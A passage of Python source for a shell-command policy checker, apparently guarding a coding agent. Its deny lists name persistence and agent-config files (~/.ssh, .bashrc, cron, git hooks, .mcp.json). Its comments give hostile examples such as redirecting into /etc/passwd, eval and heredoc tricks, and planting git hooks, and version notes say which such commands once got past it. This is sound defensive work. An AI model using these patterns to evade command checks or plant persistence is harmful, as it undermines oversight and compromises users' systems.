            self.expands = self._word_dollar = True
        elif char in _EXPANDING:
            self._word_globbed = True
        word.append(char)
        return index + 1

    def _double_quoted(self, line: str, index: int, word: list[str]) -> int:
        while index < len(line):
            char = line[index]
            if char == '"':
                return index + 1
            if char == "\\" and index + 1 < len(line) and line[index + 1] in '$`"\\\n':
                if line[index + 1] != "\n":
                    word.append(line[index + 1])
                index += 2
                continue
            if any(line.startswith(marker, index) for marker in _WORD_MARKERS):
                raise _Unanalyzable(_SUBSTITUTION)
            if char == "$":
                self.expands = self._word_dollar = True
            word.append(char)
            index += 1
        raise _Unanalyzable("it has an unclosed quote")


#: zsh's numeric range glob: ``<->``, ``<1-9>``, ``<10->``.
_ZSH_RANGE = re.compile(r"<[0-9]*-[0-9]*>", re.ASCII)
#: Words after which a command, or a ``case`` pattern, may start with ``(``.
_BEFORE_A_COMMAND = frozenset(
    {"then", "do", "else", "elif", "if", "while", "until", "!", "{", "time", "in", "coproc"}
)


def _closes_at_once(line: str, index: int) -> bool:
    """Whether the ``(`` at ``index`` is followed, after spaces, by ``)``."""
    rest = line[index + 1 :].lstrip(" \t")
    return rest.startswith(")")


_ANSI_C_ESCAPES = {
    **{"a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r"},
    **{"t": "\t", "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?"},
}
_ANSI_C_NUMBER = re.compile(
    r"x([0-9A-Fa-f]{1,2})|u([0-9A-Fa-f]{1,4})|U([0-9A-Fa-f]{1,8})|([0-7]{1,3})"
)


def _ansi_c_text(body: str, *, zsh: bool = False, keep_nul: bool = False) -> str:
    """The text bash gives a ``$'...'`` string's ``body``: ``\\n``, ``\\xHH``, ``\\uHHHH``,
    ``\\NNN`` (octal, wrapping past ``\\377`` as bash and zsh do: ``\\562`` is ``r``) and
    ``\\cX`` read as bash reads them; an escape it does not know keeps its backslash. A NUL
    ends bash's text, as the C string bash builds ends there (``$'rm\\0x'`` runs ``rm``).
    With ``zsh``, as zsh reads it: an unknown escape loses its backslash (``$'r\\m'`` is
    ``rm``), ``\\c`` is a plain ``c``, ``\\x`` / ``\\u`` / ``\\U`` with no digit is a NUL,
    and a NUL stays in the text (the word ends there when it is run)."""
    out: list[str] = []
    index = 0
    while index < len(body):
        char = body[index]
        if char != "\\" or index + 1 >= len(body):
            out.append(char)
            index += 1
            continue
        following = body[index + 1]
        number = _ANSI_C_NUMBER.match(body, index + 1)
        if following in _ANSI_C_ESCAPES:
            out.append(_ANSI_C_ESCAPES[following])
            index += 2
        elif following == "c" and index + 2 < len(body) and not zsh:
            out.append(chr(ord(body[index + 2]) & 0x1F))
            index += 3
        elif zsh and following in "xuU" and number is None:
            out.append("\x00")
            index += 2
        elif number is not None:
            digits = next(group for group in number.groups() if group is not None)
            octal = number.group(4) is not None
            code = int(digits, 8 if octal else 16) & (0xFF if octal else -1)
            out.append(chr(code) if code <= _MAX_CODE else number.group(0))
            index = number.end()
        else:
            out.append(following if zsh else body[index : index + 2])
            index += 2
        if out and out[-1] == "\x00" and not (zsh or keep_nul):
            out.pop()
            break
    return "".join(out)


class _Segment(list[str]):
    """One command of a scanned line, with where it sits (1.2.1): ``at`` is the line's
    number in the walk, then its place in that line (a line ``eval`` runs is placed inside
    ``eval``'s own place, since it runs there, in the same shell). ``plain`` says the shell
    surely runs it, in the line's own shell, before every later command of the line: not
    in a pipeline, a subshell, the background, a compound command's body or a case arm,
    not after ``&&`` or ``||``, and not in a line with a heredoc, whose body this scanner
    reads as commands. Only a ``plain`` assignment gives a value a later ``$NAME`` is
    sure to have (:meth:`_Walk.sure_of`), and only to a ``$NAME`` within its ``scope``: the
    line it sits in, the line around it for a line ``eval`` runs, and for the text ``trap``
    or ``alias`` stores, that text alone (it runs later, or never)."""

    at: tuple[int, ...] = ()
    plain: bool = False
    #: (1.3.0) ``plain``, but a heredoc in the line does not end it: read only by
    #: :meth:`_Walk.known_argvs`, whose commands only add refusals (a heredoc body read as
    #: commands can only add a value or a reset)
    loose: bool = False
    #: (1.3.0) the segment's line has a heredoc body (:attr:`_Line.body_heredoc`), scanned
    #: as commands though bash never runs it: :meth:`_Walk.known_argvs` then reads no reset
    #: and every value the line gives
    body_line: bool = False
    scope: tuple[int, ...] = ()


#: Where a word split out of a command's shell text sits: after anything that text sets.
_TEXT_END = 1 << 30


def _split_place(program: str, at: tuple[int, ...] | None) -> tuple[int, ...] | None:
    """Where the read check places a word it split out of ``program``'s shell text (1.2.1):
    eval's at the end of its own text, which runs here; trap's and alias's at the command
    (the text runs later, so its own assignments count for none of it, as before 1.2.1);
    what ``echo`` or ``printf`` print at the command; any other text (su, ssh, ``flock -c``,
    a shell named later) runs in another shell, which has none of this line's values."""
    if at is None:
        return None
    if program == "eval":
        return (*at, _TEXT_END)
    if program in ("trap", "alias") or program in _NON_READERS:
        return at
    return None


#: The words of compound commands, function definitions and coprocesses (1.2.1, for
#: :attr:`_Segment.plain`): from the first one a line holds on, no command of the line is
#: plain. Counting openers against closers was fooled by a quoted ``'fi'``, a case arm's
#: ``)`` and a keyword after ``then``, so the rule is the simpler one.
_COMPOUND_WORDS = frozenset(
    {"if", "then", "elif", "else", "fi", "while", "until", "for", "select", "do", "done"}
    | {"case", "esac", "{", "}", "function", "coproc"}
)


def _opens_compound(words: list[str]) -> bool:
    """Whether a command's leading words hold a compound-command word (after ``!``,
    ``time`` and its ``-p``)."""
    for word in words:
        if word in _COMPOUND_WORDS:
            return True
        if word not in ("!", "time", "-p"):
            return False
    return False


def _segments(
    line: str,
    walk: _Walk | None = None,
    within: tuple[tuple[int, ...], bool, tuple[int, ...]] | None = None,
    beside: bool = False,
) -> list[list[str]]:
    """The commands of a shell line: split at ``;`` ``&&`` ``||`` ``|`` ``&``, newlines and
    parentheses, with redirections taken out. Leading ``NAME=value`` words stay, for
    :meth:`_Walk.command` to refuse or follow (:func:`_command_words`). Each redirection
    that writes is recorded on ``walk.writes`` with its target, a redirection with no
    command (``ls; >/etc/passwd``) included. Since 1.2.1 each is a :class:`_Segment`:
    ``within`` places a line ``eval`` runs at ``eval``'s own place, and whether that is
    plain, and the scope its values reach; any other line is numbered on ``walk``."""
    mode = walk.decode if walk is not None else 0
    scanned = _Line.scan(line, {_ALIAS_READING: 1, _ALIAS_ZSH: 2}.get(mode, mode))
    if within is not None:
        base, outer_plain, scope = within
    else:
        base, outer_plain = ((walk.next_line(),) if walk is not None else (0,)), True
        scope = base
    if scanned.heredoc:
        # `cat <<EOF` then `'`id`'` runs id: the shell reads the body, not this scanner.
        _refuse_substitution_in([line])
    if walk is not None:
        walk.expands = walk.expands or scanned.expands
        walk.dollar |= scanned.dollar
        walk.globbed |= scanned.globbed
        walk.decoded.update(scanned.decoded)
        for written, texts in scanned.meanings.items():
            known = walk.meanings.setdefault(written, [])
            known += [text for text in texts if text not in known]
        walk.plain |= scanned.plain
        walk.zsh_differs = walk.zsh_differs or scanned.zsh_differs
        prompts = scanned.arrays & _PROMPT_VARIABLES
        if prompts:  # (1.3.1) `PS4=('$(...)')` sets PS4 to an element the policy cannot judge
            raise _SetsVariable(f"it sets {sorted(prompts)[0]}")
        if beside:  # (1.2.1) text only 1.2.1 walks: its arrays unsure the name, as resets do
            walk.reset |= scanned.arrays
        else:
            walk.arrays |= scanned.arrays
        walk.stdin_fed = walk.stdin_fed or any(
            is_operator and (text in ("|", "|&") or "<" in text)
            for text, is_operator in scanned.tokens
        )
    segments: list[list[str]] = []
    current: list[str] = []
    writes: list[tuple[str, str]] = []  # this command's (operator, target)
    reads: list[tuple[str, str]] = []  # and the files it reads from (0.21.0)
    redirect: str | None = None  # the operator whose target is the next word
    # where the next command sits, and whether it is plain (1.2.1): not once a compound
    # command, a function or a parenthesis has started in the line
    compound = False
    before: str | None = None

    def close(after: str | None) -> None:
        nonlocal compound
        segment = _Segment(current)
        segment.at = (*base, len(segments))
        segment.scope = scope
        segment.plain = (
            outer_plain
            and not scanned.heredoc
            and not compound
            and before in (None, ";")
            and after not in ("|", "|&", "&")
        )
        segment.loose = (
            outer_plain and not compound and before in (None, ";") and after not in ("|", "|&", "&")
        )
        segment.body_line = scanned.body_heredoc
        compound = compound or _opens_compound(current)
        if walk is not None and "coproc" in current[: _keyword_end(current) + 1]:
            walk.stdin_fed = True  # (1.2.1) zsh's `coproc su root; print -p id`
        _record_redirects(current, writes, reads, walk, segment.at)
        segments.append(segment)

    for text, is_operator in scanned.tokens:
        if redirect is not None and not is_operator:
            if redirect == "<<<" and walk is not None:
                walk.herestrings.append(text)
                walk.herestring_at.append((*base, len(segments)))
            if _writes(redirect, text):
                writes.append((redirect, text))
            if _reads(redirect, text):
                reads.append((redirect, text))
            redirect = None
        elif is_operator and ("<" in text or ">" in text):
            if current and current[-1].isdigit():
                current.pop()  # the file descriptor of `2>err`
            redirect = text
        elif is_operator:
            close(text)
            compound = compound or text in ("(", ")")
            current, writes, reads, redirect, before = [], [], [], None, text
        else:
            current.append(text)
    close(None)
    return [segment for segment in segments if segment]


def _record_redirects(
    segment: list[str],
    writes: list[tuple[str, str]],
    reads: list[tuple[str, str]],
    walk: _Walk | None,
    at: tuple[int, ...] | None = None,
) -> None:
    """Put one command's writes and reads on ``walk``, each with the command's program
    (and, for a read, where the command sits)."""
    if walk is None or not (writes or reads):
        return
    program = next((_program(word) for word in segment if not _is_assignment(word)), "")
    walk.writes += [_Write(operator, target, program) for operator, target in writes]
    walk.reads += [_Write(operator, target, program, at) for operator, target in reads]


def _command_words(
    segment: list[str], followed: list[Inner] | None = None, *, lenient: bool = False
) -> list[str]:
    """``segment`` without its leading ``NAME=value`` words, refusing one that changes
    which program runs or how it loads. The value of a :data:`_FOLLOWED_ENV_VARS` one
    (``PAGER=less``) goes on ``followed``, a line to judge; with no ``followed`` it is
    dropped, for callers that only look for a command."""
    index = 0
    while index < len(segment) and _is_assignment(segment[index]):
        name, _, value = segment[index].partition("=")
        name = name.removesuffix("+")
        if _dangerous_assignment(segment[index]) and not lenient:
            raise _SetsVariable(f"it sets {name}")
        if name in _FOLLOWED_ENV_VARS and value and followed is not None:
            followed.append(value)
        index += 1
    words = segment[index:]
    if not lenient:
        _refuse_declared(words)
        _refuse_prompt_setters(words)
        if words and _tool_name(words[0]) in _SHELL_PREFIX_PROGRAMS:
            for word in segment[:index]:
                if _variable(word) == "SHELL":  # (1.3.1) split and gdb run lines in $SHELL
                    raise _SetsVariable("it sets SHELL")
        if words and _tool_name(words[0]) in ("make", "gmake"):
            for word in segment[:index]:  # (1.3.1) make reads the environment as variables
                if _make_value_runs(word.partition("=")[2]):
                    raise _Unanalyzable("it hands make a variable that runs a command")
            if followed is not None:  # `CC=env CFLAGS='sh -c id' make`: as on its command line
                followed += _make_program_lines(segment[:index])
        if words and _SUBSCRIPTED.match(words[0]) and _dangerous_assignment(words[0]):
            raise _SetsVariable(f"it sets {_variable(words[0]).split('[', 1)[0]}")
    if followed is not None:  # (1.3.1) `export PAGER=x` names the program as a prefix does
        for word in _declared(words):
            name, eq, value = word.partition("=")
            if eq and value and name.removesuffix("+") in _FOLLOWED_ENV_VARS:
                followed.append(value)
    return words


#: Tools that run commands from a startup file under ``$HOME`` or ``$XDG_CONFIG_HOME``
#: (1.3.1): ``.psqlrc``, ``.my.cnf``, ``sqlite3/sqliterc``, ``.gdbinit``, ``.rpmmacros``.
_RC_FILE_TOOLS = frozenset(
    {"psql", "mysql", "mariadb", "sqlite3", "gdb", "gdb-multiarch", "rpm", "rpmquery"}
    | {"rpmspec", "rpmbuild", "rpmkeys", "rpmsign", "dpkg", "apt-get", "apt", "aptitude"}
)
_HOME_VARIABLES = frozenset({"HOME", "XDG_CONFIG_HOME"})
#: Programs that run a command in ``$SHELL`` (1.3.1): split's ``--filter``, gdb's ``run``.
_SHELL_PREFIX_PROGRAMS = frozenset({"split", "gsplit", "gdb", "gdb-multiarch"})


def _make_value_runs(value: str) -> bool:
    """Whether a value make reads as a variable runs something when a recipe expands it
    (1.3.1): a make expansion (``$(``, ``${``) or shell syntax, since a recipe pastes the
    value into a shell line (``CFLAGS='; cmd;'``)."""
    return "$(" in value or "${" in value or any(c in value for c in ";|&<>`\n")


#: Variables whose setting by a setter the line does not show is refused (1.3.1): the prompt
#: strings, and the exported ones that pick startup files or the shell a tool runs.
_SETTER_GUARDED = _PROMPT_VARIABLES | {"HOME", "XDG_CONFIG_HOME", "SHELL"}


def _setter_operands(words: list[str]) -> list[str]:
    """The variable names a setter's operands give, subscripts kept (1.3.1): ``printf
    -v NAME``, and the operands of ``read``, ``mapfile``, ``readarray``, ``getopts``,
    ``vared`` and ``nameref``."""
    program = _program(words[0]) if words else ""
    rest = words[1:]
    if program == "printf":
        named = [rest[i + 1] for i, w in enumerate(rest[:-1]) if w == "-v"]
        return named + [w[2:] for w in rest if w.startswith("-v") and len(w) > 2]
    if program in ("read", "mapfile", "readarray", "getopts", "vared", "nameref"):
        return [w for w in rest if not w.startswith("-")]
    return []


#: A subscripted assignment (``PS4[0]=x``), which bash reads as one though
#: :func:`_is_assignment` does not (1.3.1).
_SUBSCRIPTED = re.compile(r"[A-Za-z_]\w*\[[^\]]*\]\+?=", re.S)


def _refuse_prompt_setters(words: list[str]) -> None:
    """Refuse a command that sets a prompt string, or ``HOME``, ``XDG_CONFIG_HOME`` or
    ``SHELL`` (already exported, so a change reaches every child), to a value the line does
    not show (1.3.1): ``read``, ``printf -v``, ``mapfile``, ``getopts`` and the like naming
    one (:func:`_reset_variables`, :func:`_unread_variables`, a subscript kept), a nameref
    to one (``declare -n r=PS4``), a ``for`` loop over "$@" or, for a prompt, over an
    expansion, a ``${NAME:=...}``, and a setter whose name is a ``$`` value. ``unset`` is
    not a setter."""
    end = _keyword_end(words, assignments=True)
    rest = words[end:]
    loop = next((i for i, w in enumerate(words[: end + 1]) if w in ("for", "select")), None)
    if loop is not None:  # `for PS4 in '$(...)'`: the keywords include the `for` itself
        for name, value in _loop_values(words[loop:]):
            if name in _PROMPT_VARIABLES and _prompt_runs(value):
                raise _SetsVariable(f"it sets {name}")
        unread = _unread_variables(words[loop:]) & _SETTER_GUARDED  # `for PS4; do`: "$@"
        if unread:
            raise _SetsVariable(f"it sets {sorted(unread)[0]}")
    if not rest or _program(rest[0]) == "unset":
        return
    for name in _setter_operands(rest):  # `printf -v 'PS4[0]'`, `read PS4[0]`
        if name.split("[", 1)[0] in _SETTER_GUARDED:
            raise _SetsVariable(f"it sets {name.split('[', 1)[0]}")
    reset = _reset_variables(words)
    if _EVERY_VARIABLE in reset and _program(rest[0]) in _NAMING_PROGRAMS:
        raise _SetsVariable("it sets a variable a `$` value names")  # `printf -v "$V"`
    named = (reset | _unread_variables(rest) | _expansion_assignments(words)) & _SETTER_GUARDED
    nameref = _declaring_program(rest) in _DECLARING_BUILTINS and any(
        w.startswith("-") and "n" in w[1:] for w in rest[1:]
    )
    for word in _declared(rest):
        target = word.partition("=")[2]
        if nameref and target.split("[", 1)[0] in _SETTER_GUARDED:
            named.add(target.split("[", 1)[0])
        if word.split("[", 1)[0].split("=", 1)[0] in _PROMPT_VARIABLES and "=(" in word:
            named.add(word.split("[", 1)[0].split("=", 1)[0])
    for name, value in _loop_values(rest):
        if name in _PROMPT_VARIABLES and _prompt_runs(value):
            named.add(name)
    if named:
        raise _SetsVariable(f"it sets {sorted(named)[0]}")


#: Shell keywords and precommand words a command can follow (1.2.0, for the further
#: readings only: on the first one they stay the program, as before, so no verdict drops).
_COMMAND_PREFIXES = frozenset(
    {"then", "do", "else", "elif", "if", "while", "until", "!", "{", "time", "coproc"}
    | {"exec", "command", "builtin", "noglob", "nocorrect", "-", "function", "repeat"}
)


def _without_prefixes(argv: list[str], followed: list[Inner]) -> list[str]:
    """``argv`` with the keywords and precommand words in front of its command taken out
    (``time -p``, ``exec -la NAME``, ``command -p``, ``! { if``, ``coproc NAME {``,
    ``function NAME {`` (its body, as if called), zsh's ``repeat COUNT``), and the
    ``NAME=value`` words after them handled as :func:`_command_words` does."""
    stripped = False
    while argv and argv[0] in _COMMAND_PREFIXES:
        word, argv, stripped = argv[0], argv[1:], True
        if word in ("function", "repeat"):  # the function's name, the repeat count
            argv = argv[1:]
            if word == "function" and argv and argv[0] == "()":
                argv = argv[1:]
            continue
        if word == "coproc" and len(argv) > 1 and argv[1] == "{":  # coproc NAME { ... }
            argv = argv[1:]
            continue
        while argv and argv[0].startswith("-") and len(argv[0]) > 1 and argv[0] != "--":
            # exec's -a takes a name, also at the end of a cluster (`exec -la NAME`)
            argv = argv[2:] if word == "exec" and argv[0].endswith("a") else argv[1:]
        if argv and argv[0] == "--":
            argv = argv[1:]
    return _command_words(argv, followed) if stripped else argv


def _declared(words: list[str]) -> list[str]:
    """The operands of ``export`` / ``declare`` / ``typeset`` / ``local`` / ``readonly``
    (also after ``builtin`` or ``command``), options left out; [] for any other command."""
    index = 0  # (1.2.1) by index: slicing per option was quadratic
    while index < len(words) and words[index] in ("builtin", "command"):
        index += 1
        while index < len(words) and words[index].startswith("-"):
            index += 1
    if index >= len(words) or _program(words[index]) not in _DECLARING_BUILTINS:
        return []
    return [word for word in words[index + 1 :] if not word.startswith(("-", "+"))]


def _declaring_program(words: list[str]) -> str:
    """The declaring builtin :func:`_declared` reads, past ``builtin`` / ``command``."""
    index = 0
    while index < len(words) and words[index] in ("builtin", "command"):
        index += 1
        while index < len(words) and words[index].startswith("-"):
            index += 1
    return _program(words[index]) if index < len(words) else ""


def _variable(word: str) -> str:
    return word.split("=", 1)[0].removesuffix("+")


def _refuse_declared(words: list[str]) -> None:
    """Refuse a declaring builtin (:func:`_declared`) naming a variable
    :func:`_dangerous_assignment` refuses, or (1.3.1) one whose name is a ``$`` value
    (``export "$V=/tmp/x.so"``), which may be any of them."""
    for word in _declared(words):
        if _dangerous_assignment(word):
            raise _SetsVariable(f"it sets {_variable(word)}")
        if "$" in _variable(word) or "`" in _variable(word):
            raise _SetsVariable("it sets a variable a `$` value names")


def _assignments(segment: list[str]) -> list[tuple[str, str]]:
    """The ``(name, value)`` pairs a command sets: its leading ``NAME=value`` words, or a
    declaring builtin's ``NAME=value`` operands."""
    pairs: list[tuple[str, str]] = []
    index = 0
    while index < len(segment) and _is_assignment(segment[index]):
        name, _, value = segment[index].partition("=")
        pairs.append((name.removesuffix("+"), value))
        index += 1
    for word in _declared(segment[index:]):
        name, eq, value = word.partition("=")
        if eq and name.removesuffix("+").isidentifier():
            pairs.append((name.removesuffix("+"), value))
    return pairs


def _loop_values(segment: list[str]) -> list[tuple[str, str]]:
    """The values a ``for`` / ``select`` loop gives its variable (``for X in a b``), and the
    ``NAME=value`` words of ``eval``'s text."""
    if len(segment) >= 3 and segment[0] in ("for", "select") and segment[2] == "in":
        return [(segment[1], word) for word in segment[3:]] if segment[1].isidentifier() else []
    if segment and _program(segment[0]) == "eval":
        pairs: list[tuple[str, str]] = []
        for token in _shell_text_words(segment):
            name, eq, value = token.partition("=")
            if eq and name.removesuffix("+").isidentifier():
                pairs.append((name.removesuffix("+"), value))
        return pairs
    return []


def _keyword_end(words: list[str], index: int = 0, *, assignments: bool = False) -> int:
    """Where the command starts in ``words`` from ``index``, past keywords and precommand
    words (``while read F``, ``if``, ``command -p read F``, ``! read F``, ``{ read F``) and,
    with ``assignments``, ``NAME=value`` prefixes (``LC_ALL=C read F``), 1.2.1. One pass."""
    while index < len(words):
        word = words[index]
        if assignments and _is_assignment(word):
            index += 1
            continue
        if word not in _COMMAND_PREFIXES and word not in _COMPOUND_WORDS:
            break
        index += 1
        while word in ("command", "builtin", "exec") and index < len(words):
            if not (words[index].startswith("-") and len(words[index]) > 1):
                break
            index += 1
    return index


def _past_keywords(words: list[str]) -> list[str]:
    """``words`` past the keywords and precommand words in front of the command (1.2.1)."""
    return words[_keyword_end(words) :]


#: zsh builtins that set a variable from input or a lookup (1.2.1, :func:`_reset_variables`).
_ZSH_SETTERS = frozenset({"sysread", "getln", "zstyle", "zparseopts", "strftime", "zpty"})
#: Builtins that name the variable they set in an operand (1.2.1).
_NAMING_PROGRAMS = frozenset(
    {"read", "mapfile", "readarray", "printf", "print", "unset", "vared", "nameref"}
    | {"getopts", "export", "declare", "typeset", "local", "readonly", "let"}
)
#: What :func:`_reset_variables` returns for "any variable may have changed".
_EVERY_VARIABLE = "*"


def _reset_variables(segment: list[str]) -> set[str]:
    """The variables a command may set to a value the line does not show (1.2.1): what
    :func:`_unread_variables` lists, and ``read``, zsh's ``vared`` and ksh's ``nameref``,
    after keywords, precommand words and ``NAME=value`` prefixes (``while read F``,
    ``command read F``, ``LC_ALL=C read F``). A value the line gave such a variable is
    still read, but no longer sure (:meth:`_Walk.sure_of`); unlike an array it is not
    held whole, so ``${F:-.env}`` still reads ``.env``."""
    words = segment[_keyword_end(segment, assignments=True) :]
    if not words:
        return set()
    program = _program(words[0])
    rest = words[1:]
    found = set(_unread_variables(words))
    if program == "read":
        found |= {word for word in rest if not word.startswith("-")} | {"REPLY"}
        found |= {w[2:] for w in rest if w.startswith("-a") and len(w) > 2}
    if program in ("nameref", "vared", "unset"):
        found |= {_variable(w) for w in rest if not w.startswith(("-", "+"))}
    if program == "print":  # zsh's print -v NAME
        found |= {rest[i + 1] for i, w in enumerate(rest[:-1]) if w == "-v"}
    if program in _ZSH_SETTERS:  # every word that could be the variable they set
        found |= {w.rpartition("=")[2] for w in rest if not w.startswith("-")}
        found |= {w for w in rest if not w.startswith("-")}
    names = {name for name in found if name.isidentifier()}
    # a variable named by a value the shell expands (`read "$G"`, `printf -v "$G"`,
    # `declare "$G"=x`), zsh's `unset -m PATTERN`, or text emulate runs: any variable
    if program in _NAMING_PROGRAMS and any("$" in w for w in rest if not w.startswith("-")):
        names.add(_EVERY_VARIABLE)
    if (program == "unset" and "-m" in rest) or (program == "emulate" and "-c" in rest):
        names.add(_EVERY_VARIABLE)
    return names


#: ``${NAME:=WORD}`` / ``${NAME=WORD}``, which assign NAME wherever they are expanded.
_ASSIGNING_EXPANSION = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*):?=")


def _expansion_assignments(segment: list[str]) -> set[str]:
    """The variables a ``${NAME:=WORD}`` in any word assigns (1.2.1): after it, NAME's value
    is no longer the one the line gave it."""
    return {match.group(1) for word in segment for match in _ASSIGNING_EXPANSION.finditer(word)}


def _unset_names(segment: list[str]) -> list[str]:
    """The variables ``unset`` clears (1.2.1): read as empty afterwards, not as the
    environment's, so ``F=x; unset F; cat .en${F}v`` reads ``.env``."""
    words = segment[_keyword_end(segment, assignments=True) :]
    if not words or _program(words[0]) != "unset" or "-f" in words[1:]:
        return []
    return [w for w in words[1:] if not w.startswith("-") and w.isidentifier()]


def _unread_variables(segment: list[str]) -> set[str]:
    """The variables a command sets in a way the check does not follow: ``printf -v
    NAME``, a nameref (``declare -n``, ``local -n``, ``typeset -n``), ``mapfile`` /
    ``readarray``, ``getopts``, and ``for NAME`` with no ``in``."""
    if not segment:
        return set()
    program = _program(segment[0])
    words = segment[1:]
    found: set[str] = set()
    if program == "printf":
        found |= {words[i + 1] for i, w in enumerate(words[:-1]) if w == "-v"}
        found |= {w[2:] for w in words if w.startswith("-v") and len(w) > 2}
    if program in _DECLARING_BUILTINS and any(w.startswith("-") and "n" in w[1:] for w in words):
        found |= {_variable(w) for w in words if not w.startswith(("-", "+"))}
    if program in ("mapfile", "readarray"):
        operands = [w for w in words if not w.startswith("-")]
        found.add(operands[-1] if operands else "MAPFILE")
    if program == "getopts" and len(words) >= 2:
        found.add(words[1])
    if program in ("for", "select") and words and (len(words) < 2 or words[1] != "in"):
        found.add(words[0])
    return {name for name in found if name.isidentifier()}


def _sure_names(segment: list[str]) -> list[str]:
    """The variables a command gives a value in the shell itself (1.2.1): ``NAME=value``
    words with no command after them, a declaring builtin's ``NAME=value`` operands, and
    the variable of a ``for`` / ``select`` loop over a list it spells. A ``NAME=value`` in
    front of a command sets only that command's environment, so it is none of them."""
    index = 0
    while index < len(segment) and _is_assignment(segment[index]):
        index += 1
    rest = segment[index:]
    if not rest:
        return [_variable(word) for word in segment]
    if _declaring_program(rest) != "local":  # (1.2.1) `local` outside a function: nothing
        names = [_variable(word) for word in _declared(rest) if "=" in word]
    else:
        names = []
    if len(rest) > 3 and rest[0] in ("for", "select") and rest[2] == "in":
        names += [rest[1]] if rest[1].isidentifier() else []
    return names


def _assigned_names(segment: list[str]) -> list[str]:
    """The variables a command sets: its leading ``NAME=value`` words, or the operands of a
    declaring builtin."""
    names: list[str] = []
    index = 0
    while index < len(segment) and _is_assignment(segment[index]):
        names.append(_variable(segment[index]))
        index += 1
    return names + [_variable(word) for word in _declared(segment[index:])]


# --------------------------------------------------------------------------------- writes


def _anywhere(pattern: str) -> tuple[str, ...]:
    """A relative pattern as it is and below any directory (``.zshenv``, ``*/.zshenv``)."""
    if pattern.startswith(("/", "*/")):
        return (pattern,)
    return (pattern, f"*/{pattern}")


#: git metadata a redirection or a writer may not write (1.3.2): a ``.git`` file (its
#: ``gitdir:`` line sends git to another directory), a ``commondir`` file (the repository's
#: or a linked worktree's: it names the directory git reads the config from), a submodule's
#: config and hooks, and the per-worktree config (the repository's, a linked worktree's or
#: a submodule's). Each can set ``core.fsmonitor`` or a hook git runs on ``git status``
#: (Agentica's CVE-2026-154724: a nested repository planted with ``core.fsmonitor`` set).
#: ``*`` crosses ``/``, so ``.git/modules/*/commondir`` covers a nested submodule's and a
#: submodule's worktree's.
#: Named under ``worktrees/`` and ``modules/`` only: a directory a glob is cut at
#: (:func:`_glob_cuts`) is refused to writers, and ``.git/*`` would refuse
#: ``cp x .git/info/exclude``.
_GIT_METADATA = (
    *(".git", ".git/commondir", ".git/config.worktree"),
    *(".git/modules/*/config", ".git/modules/*/hooks/*"),
    *(".git/modules/*/commondir", ".git/modules/*/config.worktree"),
    *(".git/worktrees/*/commondir", ".git/worktrees/*/config.worktree"),
)
#: git's system-wide config (``PREFIX/etc/gitconfig``) under the prefixes a user owns
#: (1.3.2): Homebrew's, MacPorts', conda's and ``~/.local``. ``/etc`` and ``/usr/local``
#: are under ``/etc/*`` and ``/usr/*`` already. Named in full, never as ``*/etc/gitconfig``,
#: whose cut at ``*/etc`` would refuse every copy into a project's ``etc`` directory.
_GIT_SYSTEM_CONFIGS = (
    *("/opt/homebrew/etc/gitconfig", "/home/linuxbrew/.linuxbrew/etc/gitconfig"),
    *("/opt/local/etc/gitconfig", "/opt/conda/etc/gitconfig", "~/.local/etc/gitconfig"),
    *("~/.linuxbrew/etc/gitconfig", "~/anaconda3/etc/gitconfig"),
    *("~/miniconda3/etc/gitconfig", "~/miniforge3/etc/gitconfig"),
)
#: Where a redirection may not write: devices, system configuration and binaries, the
#: places that start a program again with nobody asking, and the files a coding agent, an
#: IDE or git reads as something to run, which ``SafePath`` refuses too
#: (``safe_types.PERSISTENCE_DENY_PATTERNS``: shell start files, cron, launchd, systemd,
#: sshd's keys, Python's startup hooks; ``safe_types.AGENT_CONFIG_DENY_PATTERNS``:
#: ``.mcp.json``, ``.claude/settings.json``, ``.vscode/tasks.json``, ``~/.gitconfig``, and
#: since 0.10.41 ``.git/hooks/*``, ``.git/config`` and ``.husky/*``). Globs, matched whatever
#: the case (``*`` crosses ``/``) against the target after ``posixpath.normpath``. Until
#: 0.10.36 the persistence group was five names under ``~``: ``~/.zprofile`` and
#: ``/root/.bashrc`` were written. Until 0.10.41 the agent-config group was missing, so
#: ``git diff --output=.git/hooks/pre-commit`` and ``> .mcp.json`` were written.
_DEFAULT_REDIRECT_DENY: tuple[str, ...] = tuple(
    dict.fromkeys(
        (
            *("/dev/*", "/etc/*", "/boot/*", "/sys/*", "/proc/*", "/bin/*", "/sbin/*", "/usr/*"),
            *("/lib/*", "/lib64/*", "/var/spool/cron/*"),
            *("~/.ssh/*", "~/.bashrc", "~/.bash_profile", "~/.profile", "~/.zshrc"),
            *(".ssh/*", "*/.ssh/*"),
            *(glob for pattern in PERSISTENCE_DENY_PATTERNS for glob in _anywhere(pattern)),
            *(glob for pattern in AGENT_CONFIG_DENY_PATTERNS for glob in _anywhere(pattern)),
            *(glob for pattern in _GIT_METADATA for glob in _anywhere(pattern)),
            *_GIT_SYSTEM_CONFIGS,
        )
    )
)
#: Targets under ``redirect_deny`` a command may still write: the null device and the
#: process's own streams.
_DEFAULT_REDIRECT_ALLOW: tuple[str, ...] = (
    *("/dev/null", "/dev/stdout", "/dev/stderr", "/dev/tty", "/dev/fd/*"),
)
#: Options with which a program writes or deletes files itself. An allow rule naming the
#: program admits a command carrying one only when the rule's option parts name it
#: (``find -delete``); deny and ask rules are unchanged. To add a program, map the name
#: ``_program`` reads it by to its options; options that launch a command belong in
#: ``_WRAPPERS`` instead (``find -exec``).
_ACTION_OPTIONS: dict[str, frozenset[str]] = {
    "find": frozenset({"-delete", "-fprint", "-fprint0", "-fprintf", "-fls"}),
}
#: Characters that leave a redirection target to the shell: a ``$`` value, a glob, a
#: brace expansion (``/de{v..v}/sda``).
_UNDECIDED_TARGET = frozenset("$*?[{")
#: Characters that make a rule word a glob rather than a literal word.
_GLOB = frozenset("*?[")

# What ``quantum_vulnerable`` reads (0.11.0): commands that generate a classical
# (Shor-breakable) key or narrow ssh's key exchange, by the program's file name
# (:func:`_quantum_program`). The readers are :data:`_QUANTUM_READERS`.

#: ssh-keygen's short options that take a value: its getopt string in OpenSSH 10.5
#: (``C:D:E:F:I:M:N:O:P:R:V:Y:Z:a:b:f:g:m:n:r:s:t:w:z:``, where ``g`` is first listed as a
#: flag, so getopt reads it as one), and ssh-keygen(1)'s synopsis.
_SSH_KEYGEN_VALUE_LETTERS = "CDEFIMNOPRVYZabfmnrstwz"
#: ssh-keygen's options that do something other than generate a key (``-l`` fingerprint,
